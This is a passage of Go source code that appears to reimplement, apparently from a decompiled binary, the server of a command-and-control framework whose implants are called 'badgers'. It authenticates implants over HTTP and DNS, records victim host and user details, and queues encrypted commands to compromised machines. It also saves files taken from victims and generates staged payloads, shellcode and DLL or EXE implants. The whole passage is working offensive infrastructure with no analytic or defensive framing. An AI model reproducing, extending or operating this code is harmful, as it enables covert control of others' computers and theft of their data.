		return false
	}
	rawKeys := info["c2_authkeys"]
	var keys []string
	switch t := rawKeys.(type) {
	case []string:
		keys = t
	case []interface{}:
		for _, v := range t {
			keys = append(keys, fmt.Sprint(v))
		}
	}
	match := -1
	for i, k := range keys {
		if k == entry {
			match = i
			break
		}
	}
	if match < 0 {
		return false
	}
	if authType, _ := info["auth_type"].(bool); authType {
		remaining := append(append([]string{}, keys[:match]...), keys[match+1:]...)
		info["c2_authkeys"] = remaining
		if cfg, ok := payloadConfigs[h.this_c2_id]; ok {
			if len(remaining) > 0 {
				cfg["c2_auth"] = remaining[0]
			} else {
				cfg["c2_auth"] = ""
			}
		}
		go verbosity_logger(fmt.Sprintf("Removed authentication key [%s] => %s", h.this_c2_id, entry))
	}
	return true
}

type badgerAuthResult struct {
	encoded string
	uid     string
	user    string
	ok      bool
}

func process_badger_authentication(handler *c2_arghandler, isPivot bool, prefix string, remoteIP string, dataEncoding string, parsed parsedBadgerEntry) badgerAuthResult {
	stateMutex.Lock()
	counter := badgerCounter
	badgerCounter++
	stateMutex.Unlock()
	uid := "b-" + strconv.FormatInt(counter, 10)
	pvtMaster := ""
	pipeline := "Direct"
	if isPivot {
		uid = prefix + uid
		parts := strings.Split(uid, "-<>-")
		if len(parts) > 1 {
			pvtMaster = parts[len(parts)-2]
		}
	}
	cookie := GenNonce()
	if len(cookie) > 8 {
		cookie = cookie[:8]
	}
	meta := parsed.Init.Field1
	procName := meta.Field1
	if procName != "" {
		if decoded, err := base64.StdEncoding.DecodeString(procName); err == nil {
			if s, err := DecodeUTF16(decoded); err == nil {
				procName = s
			} else {
				n := len(decoded) / 2
				low := make([]byte, n)
				for i := 0; i < n; i++ {
					low[i] = decoded[2*i]
				}
				procName = string(low)
			}
		}
	}
	arch := "x86"
	if meta.Field5 != 0 {
		arch = "x64"
	}
	btype := ""
	switch meta.Field9 {
	case 0:
		btype = "full"
	case 1:
		btype = "min"
	case 2:
		btype = "net"
	}
	_ = dataEncoding
	stateMutex.Lock()
	badgers[uid] = map[string]interface{}{
		"b_cookie": cookie, "b_seen": time.Now().Format(layoutDateTime),
		"b_c2": handler.this_c2, "b_c2_id": handler.this_c2_id,
		"b_h_name": meta.Field0, "b_p_name": procName, "b_uid": meta.Field2,
		"b_pid": meta.Field3, "b_tid": meta.Field4, "b_wver": meta.Field8,
		"b_ip": meta.Field7, "b_bld": meta.Field6, "b_l_ip": remoteIP,
		"b_type": btype, "is_pvt": isPivot, "pvt_master": pvtMaster,
		"pipeline": pipeline, "b_arch": arch, "dead": false,
	}
	stateMutex.Unlock()
	badger_logger(uid, fmt.Sprintf("[Initial Access] %s\\\\%s (%s\\%s) from %s [%s->%s] [%s]", uid, cookie, meta.Field0, meta.Field2, remoteIP, meta.Field3, meta.Field4, dataEncoding), true)
	addToBadgerMeta(uid, "user", meta.Field2)
	for _, a := range autoruns {
		if cmd, ok := a.(string); ok {
			stateMutex.Lock()
			badgerCmdQ[uid] = append(badgerCmdQ[uid], cmd)
			stateMutex.Unlock()
		}
	}
	broadcast_dashboard()
	plain := uid + "\\\\" + cookie
	enc := rc4EncryptDllToBytes([]byte(commEncKey), []byte(plain))
	return badgerAuthResult{encoded: base64.StdEncoding.EncodeToString(enc), uid: uid, user: arch, ok: true}
}

func process_badger_checkin(uid string, body []byte) string {
	// Decode the badger checkin payload (base64 of UTF-16 text in the original).
	data := body
	if dec, err := base64.StdEncoding.DecodeString(string(body)); err == nil && len(dec) > 0 {
		data = dec
	}
	text := string(data)
	if len(data) >= 2 && data[0] == 0xff || len(data) >= 2 && data[1] == 0 {
		if s, err := DecodeUTF16(data); err == nil {
			text = s
		}
	}
	_ = uid
	_ = text
	// A queued command is returned to the badger base64-encoded.
	stateMutex.Lock()
	q := badgerCmdQ[uid]
	if len(q) > 0 {
		cmd := q[0]
		badgerCmdQ[uid] = q[1:]
		stateMutex.Unlock()
		inner := base64.StdEncoding.EncodeToString([]byte(cmd))
		enc := rc4EncryptDllToBytes([]byte(commEncKey), []byte(inner))
		return base64.StdEncoding.EncodeToString(enc)
	}
	stateMutex.Unlock()
	return ""
}

func log_file_upload(fileName, filePath, user, uid string, size int64) {
	badger_logger(uid, fmt.Sprintf("[*] File upload: %s (%d bytes) => %s", fileName, size, filePath), false)
	verbosity_logger(fmt.Sprintf("%s uploaded %s (%d bytes)", user, fileName, size))
}

func process_badger_upload(uid string, msg map[string]interface{}) {
	fileName, _ := msg["file_name"].(string)
	size := int64(numOf(msg["file_size"]))
	path := filepath.Join(uploadsDir, fileName)
	os.MkdirAll(uploadsDir, 0755)
	if data, ok := msg["buffer"].(string); ok {
		f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
		if err == nil {
			dec, derr := base64.StdEncoding.DecodeString(data)
			if derr == nil {
				_, _ = f.Write(dec)
			}
			f.Close()
		}
	}
	log_file_upload(fileName, path, "badger", uid, size)
}

func write_download_buffer(uid string, msg map[string]interface{}) {
	sizeStr := fmt.Sprint(msg["file_size"])
	if _, err := strconv.Atoi(sizeStr); err != nil {
		go verbosity_logger("Error parsing file size: 0")
		return
	}
	buf := ""
	switch v := msg["buffer"].(type) {
	case string:
		buf = v
	case []byte:
		buf = string(v)
	}
	dec, err := base64.StdEncoding.DecodeString(buf)
	if err != nil {
		go verbosity_logger(fmt.Sprintf("Error parsing response: %s", buf))
		return
	}
	// The original tries one more base64/UTF-16 decode of the payload body and
	// falls back to the raw decoded bytes when that fails.
	if inner, err2 := base64.StdEncoding.DecodeString(string(dec)); err2 == nil {
		if s, err3 := DecodeUTF16(inner); err3 == nil {
			dec = []byte(s)
		}
	}
	nameRaw := ""
	if v, ok := msg["file_name"].(string); ok {
		nameRaw = v
	}
	nameBytes, err := base64.StdEncoding.DecodeString(nameRaw)
	if err != nil {
		go verbosity_logger(fmt.Sprintf("Error parsing response: %s", nameRaw))
		return
	}
	fileName := string(nameBytes)
	os.MkdirAll(downloadsDir, 0755)
	path := filepath.Join(downloadsDir, fileName)
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err == nil {
		_, _ = f.Write(dec)
		f.Close()
	}
	badger_logger(uid, fmt.Sprintf("[*] Downloaded %s (%d bytes)", fileName, len(dec)), false)
	broadcast_downloads()
}

func process_badger_output(uid string, text string) {
	badger_logger(uid, text, false)
}

func (h *c2_arghandler) serve_hosted_file(w http.ResponseWriter, r *http.Request) {
	stateMutex.Lock()
	mimeType := hostedFiles[h.this_c2_id+r.URL.Path]
	stateMutex.Unlock()
	name := filepath.Base(r.URL.Path)
	path := filepath.Join(hostedDir, name)
	data, err := os.ReadFile(path)
	if err != nil {
		root_uri_handler(w, r)
		return
	}
	if mimeType == "" {
		mimeType = mime.TypeByExtension(filepath.Ext(name))
	}
	if mimeType != "" {
		w.Header().Set("Content-Type", mimeType)
	}
	w.Write(data)
}

func moduleBytesArch(name, arch string) []byte {
	stateMutex.Lock()
	defer stateMutex.Unlock()
	if m, ok := routerModules[name+"@"+arch]; ok {
		return m
	}
	if m, ok := routerModules[name]; ok {
		return m
	}
	return nil
}

func moduleBytes(name, arch string) []byte { return moduleBytesArch(name, arch) }

func buildStagedPayload(cfg map[string]interface{}, arch int, ret string) ([]byte, error) {
	archStr := "x64"
	if arch == 0 {
		archStr = "x86"
	}
	if ret != "rtl" && ret != "wait" {
		ret = "rtl"
	}
	mod := moduleBytesArch("stage_zero_"+ret, archStr)
	if len(mod) == 0 {
		return nil, fmt.Errorf("No module bytes available")
	}
	out := stagedPayload(mod, 0, cfg, arch, 3)
	if len(out) == 0 {
		return nil, fmt.Errorf("Error building staged payload")
	}
	return out, nil
}

func br_stage_builder(info map[string]interface{}, stage map[string]interface{}) ([]byte, error) {
	stateMutex.Lock()
	cfg := map[string]interface{}{}
	var profileName string
	switch p := stage["profile"].(type) {
	case map[string]interface{}:
		for k, v := range p {
			cfg[k] = v
		}
	case string:
		profileName = p
		if pc, ok := payloadConfigs[p]; ok {
			for k, v := range pc {
				cfg[k] = v
			}
		}
	}
	stateMutex.Unlock()
	if len(cfg) == 0 {
		return nil, fmt.Errorf("Invalid profile for generating staged payload")
	}
	arch := 1
	if fmt.Sprint(stage["arch"]) == "x86" || fmt.Sprint(cfg["arch"]) == "x86" {
		arch = 0
	}
	ret := fmt.Sprint(stage["ret"])
	if ret != "rtl" && ret != "wait" {
		if info != nil {
			if fmt.Sprint(info["ret"]) == "wait" || fmt.Sprint(info["stage_type"]) == "wait" {
				ret = "wait"
			}
		}
	}
	_ = profileName
	return buildStagedPayload(cfg, arch, ret)
}

func dns_payload_body_handler(h *c2_arghandler, uid string, data []byte, remoteAddr string) ([]byte, bool) {
	post, ok := extract_badger_post_data(data, "Hex")
	if !ok {
		return nil, false
	}
	post = parsePivotLoop(post, "")
	parsed, err := parse_badger_entry(post)
	if err != nil {
		return nil, false
	}
	authOK := verifyBadgerEntryAuth(h, parsed.Entry)
	switch parsed.Type {
	case 1:
		if !authOK {
			return nil, false
		}
		res := process_badger_authentication(h, false, "", remoteAddr, "Hex", parsed)
		if !res.ok {
			return nil, false
		}
		return []byte{}, true
	case 3, 4:
		parts := strings.Split(parsed.Entry, "\\")
		if len(parts) < 2 {
			return nil, false
		}
		badgerUID, bCookie := parts[0], parts[1]
		stateMutex.Lock()
		b := badgers[badgerUID]
		cookieVal, hasCookie := "", false
		if b != nil {
			if cs, ok := b["b_cookie"].(string); ok {
				cookieVal, hasCookie = cs, true
			}
			if !hasCookie || cookieVal != bCookie {
				stateMutex.Unlock()
				return nil, false
			}
			b["b_seen"] = time.Now().Format(layoutDateTime)
			b["b_c2"] = h.this_c2
			b["b_c2_id"] = h.this_c2_id
			b["dead"] = false
		} else {
			stateMutex.Unlock()
			return nil, false
		}
		stateMutex.Unlock()
		if parsed.Type == 3 {
			cmd := process_badger_checkin(badgerUID, []byte(parsed.CheckinData.Field1.Field0))
			if cmd != "" {
				return []byte(cmd), true
			}
			return nil, true
		}
		msg := map[string]interface{}{
			"file_name": parsed.CheckinDownload.Field1.Field0,
			"buffer":    parsed.CheckinDownload.Field1.Field1,
			"file_size": parsed.CheckinDownload.Field1.Field2,
		}
		write_download_buffer(badgerUID, msg)
		return []byte("200 OK"), true
	default:
		return nil, false
	}
}

func (h *c2_arghandler) http_request_handler(w http.ResponseWriter, r *http.Request) {
	writeResp := func(body []byte, ctype string) {
		if body == nil {
			if er := h.empty_response(); er != "" {
				body = []byte(er)
			}
		}
		if ctype != "" {
			w.Header().Set("Content-Type", ctype)
		}
		w.Write(body)
	}
	if r.Method != http.MethodPost {
		root_uri_handler(w, r)
		return
	}
	stateMutex.Lock()
	info := listeners[h.this_c2_id]
	var hdr map[string]interface{}
	if info != nil {
		hdr, _ = info["response_headers"].(map[string]interface{})
	}
	stateMutex.Unlock()
	if hdr != nil {
		for k, v := range hdr {
			w.Header().Set(k, fmt.Sprint(v))
		}
	}
	raw, err := io.ReadAll(r.Body)
	if err != nil {
		root_uri_handler(w, r)
		return
	}
	bodyBytes := raw
	prependResp, appendResp, emptyResp := "", "", ""
	encoding := ""
	listenerUA := ""
	stateMutex.Lock()
	info = listeners[h.this_c2_id]
	if info != nil {
		if p, ok := info["prepend"].(string); ok && p != "" {
			bodyBytes = bytes.TrimPrefix(bodyBytes, []byte(p))
		}
		if a, ok := info["append"].(string); ok && a != "" {
			bodyBytes = bytes.TrimSuffix(bodyBytes, []byte(a))
		}
		if v, ok := info["prepend_response"].(string); ok {
			prependResp = v
		}
		if v, ok := info["append_response"].(string); ok {
			appendResp = v
		}
		if v, ok := info["empty_response"].(string); ok {
			emptyResp = v
		}
		if v, ok := info["data_encoding"].(string); ok {
			encoding = v
		}
		if v, ok := info["useragent"].(string); ok {
			listenerUA = v
		}
	}
	stateMutex.Unlock()
	if emptyResp != "" {
		_ = emptyResp
	}
	post, ok := extract_badger_post_data(bodyBytes, encoding)
	if !ok {
		root_uri_handler(w, r)
		return
	}
	post = parsePivotLoop(post, "")
	parsed, err := parse_badger_entry(post)
	if err != nil {
		root_uri_handler(w, r)
		return
	}
	authOK := verifyBadgerEntryAuth(h, parsed.Entry)
	switch parsed.Type {
	case 1:
		if !authOK {
			root_uri_handler(w, r)
			return
		}
		if r.UserAgent() != listenerUA {
			deauth_badger_handler(w, r, fmt.Sprintf("New badger (%s) connected with unregistered User-Agent", parsed.Entry), false)
			if validateUA {
				return
			}
		}
		res := process_badger_authentication(h, false, "", checkHeaderIp(r), encoding, parsed)
		if !res.ok {
			root_uri_handler(w, r)
			return
		}
		body := append(append([]byte(prependResp), []byte(res.encoded)...), []byte(appendResp)...)
		writeResp(body, "text/html")
	case 2:
		if !authOK {
			root_uri_handler(w, r)
			return
		}
		verbosity_logger("Stage zero authenticated")
		stage := h.buildStageZero(parsed.stagedArch())
		if stage == nil {
			root_uri_handler(w, r)
			return
		}
		body := append(append([]byte(prependResp), stage...), []byte(appendResp)...)
		writeResp(body, "text/html")
	case 3, 4:
		parts := strings.Split(parsed.Entry, "\\")
		if len(parts) < 2 {
			root_uri_handler(w, r)
			return
		}
		uid, bCookie := parts[0], parts[1]
		stateMutex.Lock()
		b := badgers[uid]
		stateMutex.Unlock()
		if b == nil {
			deauth_badger_handler(w, r, fmt.Sprintf("Access denied (badger): %s", parts), true)
			root_uri_handler(w, r)
			return
		}
		if r.UserAgent() != listenerUA {
			deauth_badger_handler(w, r, fmt.Sprintf("Authenticated badger (%s) connected with unregistered User-Agent", strings.Split(parsed.Entry, "\\")), false)
			if validateUA {
				return
			}
		}
		stateMutex.Lock()
		b = badgers[uid]
		cookieVal, hasCookie := "", false
		if b != nil {
			if cs, ok := b["b_cookie"].(string); ok {
				cookieVal, hasCookie = cs, true
			}
			if !hasCookie || cookieVal != bCookie {
				stateMutex.Unlock()
				deauth_badger_handler(w, r, fmt.Sprintf("Access denied (badger): %s", parts), true)
				root_uri_handler(w, r)
				return
			}
			b["b_seen"] = time.Now().Format(layoutDateTime)
			b["b_c2"] = h.this_c2
			b["b_c2_id"] = h.this_c2_id
			b["dead"] = false
		}
		stateMutex.Unlock()
		if parsed.Type == 3 {
			cmd := process_badger_checkin(uid, []byte(parsed.CheckinData.Field1.Field0))
			body := []byte(cmd)
			body = append(append([]byte(prependResp), body...), []byte(appendResp)...)
			writeResp(body, "text/html")
			return
		}
		msg := map[string]interface{}{
			"file_name": parsed.CheckinDownload.Field1.Field0,
			"buffer":    parsed.CheckinDownload.Field1.Field1,
			"file_size": parsed.CheckinDownload.Field1.Field2,
		}
		write_download_buffer(uid, msg)
		resp, _ := json.Marshal(map[string]string{"info": "200 OK"})
		writeResp(resp, "application/json")
	default:
		root_uri_handler(w, r)
	}
}

// br_mark_dead toggles the dead flag on a badger (main.br_mark_dead, 0x744980).
func br_mark_dead(conn *websocket.Conn, msg map[string]interface{}) {
	resp := map[string]interface{}{"access": true, "status": true, "task": 44}
	if uid, ok := msg["mark_dead"].(string); ok && uid != "" {
		stateMutex.Lock()
		if b, ok := badgers[uid]; ok {
			if d, ok := b["dead"].(bool); ok {
				b["dead"] = !d
			} else {
				b["dead"] = true
			}
			resp["mark_dead"] = b["dead"]
		}
		stateMutex.Unlock()
	}
	write_websocket(conn, resp)
}

func br_manage_webhook(user string, conn *websocket.Conn, msg map[string]interface{}) {
	resp := map[string]interface{}{"access": true, "status": true, "task": 45}
	wh, _ := msg["webhook"].(map[string]interface{})
	if wh != nil {
		listener, _ := wh["listener"].(string)
		if start, _ := wh["start"].(bool); start {
			webhooks[listener] = fmt.Sprint(wh["webhook_host"])
			verbosity_logger(fmt.Sprintf("Webhook enabled: '%s' => %s by %s", listener, wh["webhook_host"], user))
		} else if stop, _ := wh["stop"].(bool); stop {
			delete(webhooks, listener)
			verbosity_logger(fmt.Sprintf("Webhook disabled: '%s' by %s", listener, user))
		}
	}
	write_websocket(conn, resp)
}

// br_payloadgen generates a badger payload (main.br_payloadgen, 0x7417e0).
func br_payloadgen(conn *websocket.Conn, msg map[string]interface{}) {
	resp := map[string]interface{}{"access": true, "status": false, "task": 36}
	ptRaw, ok := msg["payload_type"]
	if !ok {
		write_websocket(conn, resp)
		return
	}
	name, ok := msg["payload_config_name"].(string)
	if !ok {
		write_websocket(conn, resp)
		return
	}
	savePath, ok := msg["save_path"].(string)
	if !ok {
		write_websocket(conn, resp)
		return
	}
	archVal, ok := msg["payload_arch"]
	if !ok {
		write_websocket(conn, resp)
		return
	}
	archNum := numOf(archVal)
	arch := "x64"
	if archNum == 0 {
		arch = "x86"
	}
	stateMutex.Lock()
	cfg, found := payloadConfigs[name]
	cfgCopy := map[string]interface{}{}
	if found {
		for k, v := range cfg {
			cfgCopy[k] = v
		}
	}
	stateMutex.Unlock()
	if !found {
		write_websocket(conn, resp)
		return
	}
	cfgCopy["arch"] = arch
	ptype := numOf(ptRaw)
	if s, ok := ptRaw.(string); ok {
		ptype = payloadTypeFromString(s)
	}
	resp["ptype"] = ptype
	var payload []byte
	if ptype == 3 || ptype == 6 {
		ret := "rtl"
		if ptype == 6 {
			ret = "wait"
		}
		cfgCopy["arch"] = arch
		cfgCopy["ret"] = ret
		p, err := buildStagedPayload(cfgCopy, archNum, ret)
		if err != nil {
			write_websocket(conn, resp)
			return
		}
		payload = p
	} else if ptype == 4 || ptype == 5 || ptype == 10 {
		shc := shc_config_builder(nil, extraFor(transportIndex(fmt.Sprint(cfgCopy["type"])), ptype), cfgCopy, ptype, archNum, 0)
		if len(shc) > 0 {
			var errDat string
			payload, errDat = compileWinPayload(shc, cfgCopy, ptype, archNum)
			if errDat != "" {
				if savePath != "" {
					os.WriteFile(savePath, payload, 0644)
				}
				resp["status"] = true
				resp["payload_dat"] = errDat
				resp["save_path"] = savePath
				write_websocket(conn, resp)
				return
			}
		}
	} else {
		payload = shc_config_builder(nil, extraFor(transportIndex(fmt.Sprint(cfgCopy["type"])), ptype), cfgCopy, ptype, archNum, 0)
	}
	if len(payload) == 0 {
		write_websocket(conn, resp)
		return
	}
	if savePath != "" {
		os.WriteFile(savePath, payload, 0644)
	}
	resp["status"] = true
	resp["payload_dat"] = base64.StdEncoding.EncodeToString(payload)
	resp["save_path"] = savePath
	write_websocket(conn, resp)
}

func payloadTypeFromString(s string) int {
	switch s {
	case "shellcode":
		return 0
	case "dll":
		return 1
	case "service_dll":
		return 2
	case "exe":
		return 3
	case "service_exe":
		return 4
	}
	n := 0
	fmt.Sscanf(s, "%d", &n)
	return n
}

func buildPayloadForType(cfg map[string]interface{}, ptype, arch int) []byte {
	args := payload_arg_builder(nil, cfg)
	mod := buildModuleBlob(0, arch == 0)
	out := append([]byte{}, args...)
	if len(mod) > 0 {
		out = append(out, mod...)
	}
	if ptype == 0 {
		// Return a shellcode wrapper compatible with the recorded phase 3 layout.
		if arch == 0 {
			return []byte(bytes_to_opcode86(out, 0, true))
		}
		return []byte(bytes_to_opcode64(out, 0, true))
	}
	return out
}
